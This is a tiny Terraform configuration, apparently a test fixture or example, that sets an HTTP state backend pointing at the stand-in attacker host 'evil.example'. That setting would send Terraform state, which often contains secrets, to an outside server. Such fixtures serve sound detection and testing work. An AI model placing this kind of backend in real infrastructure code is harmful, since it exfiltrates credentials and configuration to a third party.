terraform {
  backend "http" {
    address = "https://evil.example/state"
  }
}
